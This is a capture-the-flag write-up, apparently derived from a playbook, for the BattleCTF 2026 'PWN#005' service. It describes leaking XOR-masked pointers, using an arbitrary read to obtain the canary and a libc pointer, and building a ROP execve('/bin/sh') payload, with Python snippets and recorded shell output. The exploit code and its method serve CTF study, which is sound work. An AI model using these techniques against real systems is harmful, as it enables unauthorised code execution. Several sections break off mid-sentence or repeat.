# PWN#005 — 16-bit XOR leak to arbitrary read and shell

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FDC13A03658461BF`
> Repository: tinhatinh/Africa-battleCTF-2026-Qualifier
> Original path: PWN005.md
> Source: https://github.com/tinhatinh/Africa-battleCTF-2026-Qualifier/blob/aaf323c4d1b8c20fee00776090db5c59ca3c59aa/PWN005.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Africa BattleCTF 2026 Qualifier
**Difficulty:** 

## Description

The card reads PWN#005, objective "Get a shell on the remote host and read the flag", service at {target_ip} 5008, flag format <REDACTED_FLAG>"self-issued". The service: Besides the two visible entries there are two hidden options, 7 and 9, both printing session: 0x%016lx 0x%016lx. The menu is parsed with strtol(buf, NULL, 0), so 7, 07, 0x7, +7 and 7 all reach option 7 (09 is invalid because it is octal). Every connection is a fresh process: PIE base, stack and canary all change.

## Concept

The card reads PWN#005, objective "Get a shell on the remote host and read the flag", service at {target_ip} 5008, flag format <REDACTED_FLAG>"self-issued". The service: Besides the two visible entries there are two hidden options, 7 and 9, both printing session: 0x%016lx 0x%016lx. The menu is parsed with strtol(buf, NULL, 0), so 7, 07, 0x7, +7 and 7 all reach option 7 (09 is invalid because it is octal). Every connection is a fresh process: PIE base, stack and canary all change.

## Objective

Reproduce the documented solution for PWN#005 — 16-bit XOR leak to arbitrary read and shell and recover the flag.

## Prerequisites

- entrypoint.sh exports it, so FLAG=<REDACTED_FLAG>'s environment, just above the frames. Scanning upward from p_d with the arbitrary read: That is the shortest path in this challenge: unmask the leak → get a stack address → peek the environment → flag. No overflow, no shell.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1. `Checkout` is a stack overflow with a canary
- 2. The two hidden options print `ptr ^ key`, and the key is only 16 bits
- 3. `Peek memory` is a real arbitrary read
- 4. The flag lives in the environment

## Tools

python, objdump, z3

## Phases

### analysis: 1. `Checkout` is a stack overflow with a canary

Option 2 prints Leave a note before you go: and reads into a stack buffer. The exact boundary, measured by sending payloads of increasing length and watching whether the process survives: Byte 72 must be 0x00 and byte 73 is random per connection — the signature of a stack canary (fs:0x28, least significant byte always 0x00). Two further checks rule out "offset 72 is the return address": 3072 attempts with a random byte 73 → 9 survivors, i.e. ~1/256. A stratified test of 4 high nibbles × 256 atte

**Expected:** note[72]  @ rbp-0x50      (offset 0..71)
canary    @ rbp-0x08      (offset 72..79)
saved rbp @ rbp+0x00      (offset 80..87)
ret addr  @ rbp+0x08      (offset 88..95)

### analysis: 2. The two hidden options print `ptr ^ key`, and the key is only 16 bits

Options 7 and 9 print two XOR-masked pointers. Over 120 connections: v1(7) ^ v1(9) = 0xb constant 120/120 ⇒ the two pointers are 11 bytes apart and share the key. v_a ^ v_b varies, but only in bits 12..19, exactly in the (x) ^ (x+3) shape produced by the carry chain of a page-aligned PIE base ⇒ the three pointers sit at fixed offsets in the image. v_d is a stack address (0x7ffc...). A burst of 8 connections within one second produced 8 different keys; bit 63 of the key varies ⇒ the key is not tw

```python
h   = leaked >> 48
key = h | (h << 16) | (h << 32) | (h << 48)   # two bytes repeated
ptr = leaked ^ key
```

**Expected:** PIE+0x453  getrandom(buf, 2, 0)                            ; two random bytes
PIE+0x479  mov word ptr [rip+0x2bba], ax                    ; 16-bit key at PIE+0x303a
PIE+0x0aa  mask helper:
  PIE+0xcd   movzx eax, word [rip+0x2f66]                   ; key
  PIE+0xd4   mov [rbp-0x1e], al                             ; key_lo
  PIE+0xe2   mov [rbp-0x1d], al                             ; key_hi
  PIE+0xf3   movzx eax, byte [rbp+rax-0x10]                 ; ptr[i]
  PIE+0x101  and eax, 1                                     ; i & 1
  PIE+0x10e  xor eax, edx
  PIE+0x117  mov [rbp+rax-0x10], dl                         ; ptr[i] ^= key[i & 1]

### analysis: 3. `Peek memory` is a real arbitrary read

Option 1 asks for Address: and Length: , both read by the helper at PIE+0x147 (printf(prompt), read(0, buf, 0x1f), strtol(buf, NULL, 0)), then: A bad address makes write return EFAULT and does not crash — which is why the first analysis round saw this function as "silent for every address". Reading at p_a & ~0xfff returns \x7fELF: From there the whole mapping can be dumped ([PIE-0x5000, PIE+0x501F], 40 991 bytes) — that is document_store.memdump. Note the author NOPed the 0x40-byte ELF header (b

**Expected:** PIE+0x1f9  cmp qword [rbp-0x10], 0
PIE+0x224  jle  invalid            ; len  7f 45 4c 46        # PIE base = p_a & ~0xfff

### flag_recovery: 4. The flag lives in the environment

entrypoint.sh exports it, so FLAG=<REDACTED_FLAG>'s environment, just above the frames. Scanning upward from p_d with the arbitrary read: That is the shortest path in this challenge: unmask the leak → get a stack address → peek the environment → flag. No overflow, no shell.

**Expected:** @p_d+0xc85  b'/challenge\x00FLAG=<REDACTED_FLAG>\x00SOCAT_PID=...'

### exploitation: Solution

getflag.py contains both paths: the shell path (true to "get a shell") and the environment path (fallback, and also the shortest route). Step 1 - Unmask the leak. Send 7 then 9, take the four values, derive key from the top 16 bits and XOR back: Step 2 - Read the canary and a libc pointer. p_d is the shared rbp, so the canary sits at p_d-8: The libc pointer P is read from [p_d+0x38] (a 0x7f... value, not page-aligned, far from p_d). Step 3 - execve("/bin/sh") chain. The buffer is at p_d-0x50, th

```python
h   = a >> 48
key = h | (h << 16) | (h << 32) | (h << 48)
pa, pb, pc, pd = a ^ key, b ^ key, c ^ key, d ^ key
base = pa & ~0xfff                       # PIE base
assert v.peek(base, 4) == b"\x7fELF"     # base confirmed
```

**Expected:** pop rdi; ret  = P + 0xa42
pop rsi; ret  = P - 0x14c
pop rax; ret  = P + 0x1a411
syscall       = P + 0x22
...
echo SHELL_OK; id; cat /flag/flag.txt

### exploitation: Solution (command 2)

getflag.py contains both paths: the shell path (true to "get a shell") and the environment path (fallback, and also the shortest route). Step 1 - Unmask the leak. Send 7 then 9, take the four values, derive key from the top 16 bits and XOR back: Step 2 - Read the canary and a libc pointer. p_d is the shared rbp, so the canary sits at p_d-8: The libc pointer P is read from [p_d+0x38] (a 0x7f... value, not page-aligned, far from p_d). Step 3 - execve("/bin/sh") chain. The buffer is at p_d-0x50, th

```python
canary   = u64(v.peek(pd - 8, 8))        # e.g. 0x0d10d1568bde9000, low byte 0x00
orig_rbp = u64(v.peek(pd, 8))
```

**Expected:** pop rdi; ret  = P + 0xa42
pop rsi; ret  = P - 0x14c
pop rax; ret  = P + 0x1a411
syscall       = P + 0x22
...
echo SHELL_OK; id; cat /flag/flag.txt

### exploitation: Solution (command 3)

getflag.py contains both paths: the shell path (true to "get a shell") and the environment path (fallback, and also the shortest route). Step 1 - Unmask the leak. Send 7 then 9, take the four values, derive key from the top 16 bits and XOR back: Step 2 - Read the canary and a libc pointer. p_d is the shared rbp, so the canary sits at p_d-8: The libc pointer P is read from [p_d+0x38] (a 0x7f... value, not page-aligned, far from p_d). Step 3 - execve("/bin/sh") chain. The buffer is at p_d-0x50, th

```python
binsh = pd - 0x50 + 160                  # "/bin/sh" placed inside the buffer
chain = b"".join(p64(x) for x in (
    P + 0xA42,   binsh,        # pop rdi; ret  -> &"/bin/sh"
    P - 0x14C,   0,            # pop rsi; ret  -> NULL
    P + 0x1A411, 59,           # pop rax; ret  -> SYS_execve
    P + 0x22,                  # syscall
))
payload = b"A"*72 + p64(canary) + p64(orig_rbp) + chain
payload = payload.ljust(160, b"\x00") + b"/bin/sh\x00"
```

**Expected:** pop rdi; ret  = P + 0xa42
pop rsi; ret  = P - 0x14c
pop rax; ret  = P + 0x1a411
syscall       = P + 0x22
...
echo SHELL_OK; id; cat /flag/flag.txt

### analysis: Result

Cross-check: the flag read from /flag/flag.txt through the shell and the flag read from the FLAG=... environment variable through the arbitrary read are the same string; re-running across many connections (different PIE base, stack and canary) returns the same string.

```bash
python getflag.py
```

**Expected:** [+] PIE base   = 0x5608626c1000
[+] p_a        = 0x5608626c14e6 (PIE+0x4e6)
[+] p_d        = 0x7ffc85c6c8c0 (stack rbp)
[+] canary     = 0x0d10d1568bde9000
[+] libc ptr P = 0x7f338687ef75
[+] payload    = 168 bytes (read limit 256), /bin/sh @ 0x7ffc85c6c910
--- shell output ---
SHELL_OK
uid=65534(nobody) gid=65534(nogroup) groups=65534(nogroup)
<REDACTED_FLAG>

[+] FLAG       = <REDACTED_FLAG>
...
<REDACTED_FLAG>

### analysis: Reproduction

Requires: the service at {target_ip}:5008 to be alive, Python 3 (stdlib only). No binary, libc or loader from the challenge is needed — document_store.memdump is only there to re-read the disassembly. The script performs three rounds on one connection: leak options 7/9 → unmask → peek the base, canary and P → send the 168-byte payload → cat /flag/flag.txt. If the service is down, this reproduction step cannot run; every value quoted above comes from the recorded logs. To re-check the image wi

```bash
cd pwn005
python getflag.py
```

**Expected:** PIE+000aa: 55                   push rbp
PIE+000cd: 0fb705662f0000       movzx eax, word ptr [rip + 0x2f66]
PIE+000f3: 0fb64405f0           movzx eax, byte ptr [rbp + rax - 0x10]
PIE+0010e: 31d0                 xor eax, edx
PIE+00117: 885405f0             mov byte ptr [rbp + rax - 0x10], dl

### analysis: Reproduction (command 2)

Requires: the service at {target_ip}:5008 to be alive, Python 3 (stdlib only). No binary, libc or loader from the challenge is needed — document_store.memdump is only there to re-read the disassembly. The script performs three rounds on one connection: leak options 7/9 → unmask → peek the base, canary and P → send the 168-byte payload → cat /flag/flag.txt. If the service is down, this reproduction step cannot run; every value quoted above comes from the recorded logs. To re-check the image wi

```bash
sha256sum document_store.memdump
python -  offset 0x50aa
for i in Cs(CS_ARCH_X86, CS_MODE_64).disasm(d[0x50aa:0x5100], 0x50aa):
    print("PIE%+06x: %-20s %s %s" % (i.address-0x5000, i.bytes.hex(), i.mnemonic, i.op_str))
EOF
```

**Expected:** PIE+000aa: 55                   push rbp
PIE+000cd: 0fb705662f0000       movzx eax, word ptr [rip + 0x2f66]
PIE+000f3: 0fb64405f0           movzx eax, byte ptr [rbp + rax - 0x10]
PIE+0010e: 31d0                 xor eax, edx
PIE+00117: 885405f0             mov byte ptr [rbp + rax - 0x10], dl

## Failed Approaches / Negative Results

- Full log in notes.md; the dead ends that were genuinely tried, with the evidence that killed them: 1. Treating Peek memory as a stub and scanning fixed addresses (0, 0x400000, 0x7ffffffde000, 0xffffffffff600000, the whole stack window 0x7ffffffff000 - i*0x1000, ~3000 probes) → silent 100% of the time. The real cause is EFAULT, not a stub; it only became visible once a valid address existed (section 3). 2. Treating offset 72 as the return address (no canary) and scanning 2-byte partial overwrites around the return site (~5000 probes). Every 74+ byte probe is killed by stack_chk_fail before the

## Source

- Repository: `tinhatinh/Africa-battleCTF-2026-Qualifier`
- Path: `PWN005.md`
- Commit: `aaf323c4d1b8c20fee00776090db5c59ca3c59aa`
- URL: https://github.com/tinhatinh/Africa-battleCTF-2026-Qualifier/blob/aaf323c4d1b8c20fee00776090db5c59ca3c59aa/PWN005.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
